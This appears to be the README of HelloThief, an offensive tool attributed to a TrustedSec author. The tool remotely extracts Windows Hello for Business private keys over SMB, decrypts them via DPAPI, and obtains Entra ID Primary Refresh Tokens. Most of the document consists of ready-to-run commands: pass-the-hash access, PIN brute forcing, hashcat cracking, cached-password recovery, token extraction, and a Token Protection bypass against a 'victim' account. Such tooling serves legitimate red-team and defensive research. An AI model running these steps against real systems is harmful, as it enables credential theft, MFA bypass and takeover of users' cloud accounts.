# HelloThief
HelloThief
  _   _      _ _     _____ _     _      __
 | | | | ___| | | __|_   _| |__ (_) ___ / _|
 | |_| |/ _ \ | |/ _ \| | | '_ \| |/ _ \ |_
 |  _  |  __/ | | (_) | | | | | | |  __/  _|
 |_| |_|\___|_|_|\___/|_| |_| |_|_|\___|_|
​
Remote Windows Hello for Business key extraction and Entra ID authentication. Pulls WHfB private keys from Entra joined Windows devices over SMB, decrypts them via DPAPI, and authenticates to Entra ID for a Primary Refresh Token (PRT) with MFA claim satisfied.
Author: Justin Mahon, TrustedSec
What It Does
HelloThief performs the full WHfB attack chain in a single tool:
Connects to the target over SMB (C$ share) and collects NGC containers, CNG keys, DPAPI master keys, and SYSTEM/SECURITY registry hives
Extracts DPAPI_SYSTEM LSA secret from the hives and decrypts system scope master keys
Parses NGC container structure to identify the protector key GUID and encrypted InputData
Decrypts the protector CNG key using the master key + user PIN to extract the RSA private key
RSA decrypts InputData to extract DecryptPIN and SignPIN
Decrypts the authentication key (login.windows.net binding) using SignPIN
Signs a nested JWT with the auth key and device transport key to request a PRT from Entra ID
Exchanges the PRT for access tokens against Microsoft Graph, Azure Management, and other resources
The tool also supports cached password recovery via DPAPI vault decryption, WAM/TokenBroker token cache extraction, Proof of Possession (PoP) token signing for Token Protection bypass, and CacheData CredKey extraction from the CloudAP cache.
Requirements
Target: Windows 10/11 Entra joined device with WHfB enrolled using Software KSP (no TPM). TPM backed keys cannot be extracted remotely.
Access: Local administrator credentials on the target (password, NTLM hash, or LM hash) for SMB and remote registry access.
Python 3.8+ with the following packages:
pip install impacket dpapick3 pycryptodome cryptography pyjwt requests
​
Package
Purpose
impacket
SMB connection, remote registry, service control
dpapick3
DPAPI master key and blob decryption
pycryptodome
RSA operations, AES, PKCS1 v1.5
cryptography
ECDSA/ECDH key operations, x509 cert parsing, PBKDF2
pyjwt
JWT creation and signing for Entra ID auth
requests
HTTP requests to Azure AD token endpoints
Usage
Remote Extraction (Known PIN)
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin 1397
​
Remote Extraction with NTLM Hash
python3 hellothief.py remote -t 192.168.1.10 -u Administrator --nthash aad3b435b51404eeaad3b435b51404ee
​
PIN Brute Force (4 Digit Numeric)
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin-brute --pin-length 4
​
PIN Brute Force (Alphanumeric)
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin-brute --pin-complex
​
PIN Brute Force (Wordlist)
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --pin-wordlist pins.txt
​
Export Hashcat Hash Only (Mode 28100)
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' --hashcat-only
​
Then crack offline:
# Numeric PIN
hashcat -m 28100 whfb_pin.hc28100 -a 3 ?d?d?d?d?d?d?d?d

# Alphanumeric PIN
hashcat -m 28100 whfb_pin.hc28100 -a 3 ?a?a?a?a?a?a?a?a
​
Full Chain with Entra ID Authentication
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' \
    --pin 1397 --entra-user victim@contoso.onmicrosoft.com
​
Full Chain with Password Recovery and Token Extraction
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' \
    --pin 1397 --entra-user victim@contoso.onmicrosoft.com \
    --recover-password --tokens
​
PoP Token Signing (Token Protection Bypass)
python3 hellothief.py remote -t 192.168.1.10 -u Administrator -p 'Password123' \
    --pin 1397 --entra-user victim@contoso.onmicrosoft.com --pop
​
Offline Mode (Pre Collected Artifacts)
If you already have the artifacts (from manual collection, another tool, or a previous HelloThief run):
python3 hellothief.py offline --loot-dir ./loot --pin 1397 --entra-user victim@contoso.onmicrosoft.com
​
Expected directory structure for offline mode:
loot/
├── Ngc/                    # NGC container directory
├── CryptoKeys/             # CNG key files
├── MasterKeys/             # DPAPI master key files
├── SYSTEM                  # SYSTEM registry hive
├── SECURITY                # SECURITY registry hive
├── MachineCryptoKeys/      # (optional) Machine scope CNG keys
├── SystemMasterKeys/       # (optional) System scope master keys
├── Certs/                  # (optional) Device certificates
└── TokenCache/             # (optional) WAM token broker cache
​
Output
HelloThief writes all extracted material to the loot directory:
File
Contents
whfb_{guid}.pem
Decrypted WHfB protector RSA key
auth_key_{userid}.pem
Entra ID authentication key (login.windows.net)
vault_key_{userid}.pem
Vault decryption key
device_rsa.pem
Device RSA private key
device.pem
Device certificate (PEM)
transport_{kid}.pem
ECDSA P256 transport key
prt.txt
Primary Refresh Token
session_key.txt
PRT session key
token_*.json
Access tokens per resource
pop_*.txt
PoP signed JWTs
recovered_password_{userid}.txt
Recovered cached Entra password
whfb_pin_{userid}.hc28100
Hashcat hash for offline cracking
wam_tokens/
Extracted WAM/TokenBroker cached tokens
All PEM keys are exported in roadtx compatible format. If HelloThief cannot obtain a session key (e.g., ECDH negotiation fails), it prints the equivalent roadtx commands to continue manually.
